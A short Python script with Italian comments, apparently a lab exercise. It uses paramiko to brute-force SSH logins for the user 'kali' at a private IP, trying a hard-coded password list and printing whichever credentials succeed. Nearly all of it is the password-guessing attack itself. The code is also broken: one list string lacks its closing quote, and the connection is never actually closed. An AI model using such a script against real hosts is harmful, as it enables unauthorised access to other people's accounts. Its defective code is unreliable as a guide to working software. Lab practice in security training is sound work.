
import paramiko

#definisco la funzione che prova ad autenticarsi con username, hostname e password
def test_authentication(username, hostname, password):
    #creo un client SSH
    client = paramiko.SSHClient()
    #imposta la politica per accettare automaticamente chiavi sconosciute
    #autoaddpolicy accetta automaticamente la chiave del server senza chiedere conferma
    client.set_missing_host_key_policy(paramiko.AutoAddPolicy())

    #inizia un blocco try per gestire le eccezioni
    try:
        #prova a connettersi al server SSH con username e password, se l'autenticazione funziona la connessione è stabilita
        #se la password è sbagliata viene sollevata un'eccezione di tipo AuthenticationException
        client.connect(hostname, username=username, password=password)
        # se la connessione ha successo stampo le credenziali e ritorno True 
        print(f"Authentication successful: {username}:{password}")
        return True
    
    #Se durante connect() scatta un’eccezione di tipo AuthenticationException (password errata), si entra 
    except paramiko.AuthenticationException:
        #Stampa che l’autenticazione è fallita, mostrando utente e password provata
        print(f"Authentication failed: {username}:{password}")
        return False
    
    #con finally chiudo la connessione
    finally:
     client.close

#lista di password da provare
passwords = ["password", "segreta", "p8ssw0rd", "kali", "ciao", "ForzaJuventus, "smartworking", "246910", "qwerty"]
#clicando sulla lista di password,provo a sutenciarmi con ognuna di esse
for p in passwords:
    #Per ciascuna password chiama la funzione test_authentication con username = "kali", hostname = "192.168.1.95" e password = p. 
    #Se la funzione ritorna True cioè autenticazione riuscita, entra nel corpo dell'if.
    if test_authentication("kali", "192.168.1.95", p):
        #Se l’autenticazione ha avuto successo, break esce dal ciclo: non prova altre password dopo il primo successo.
        break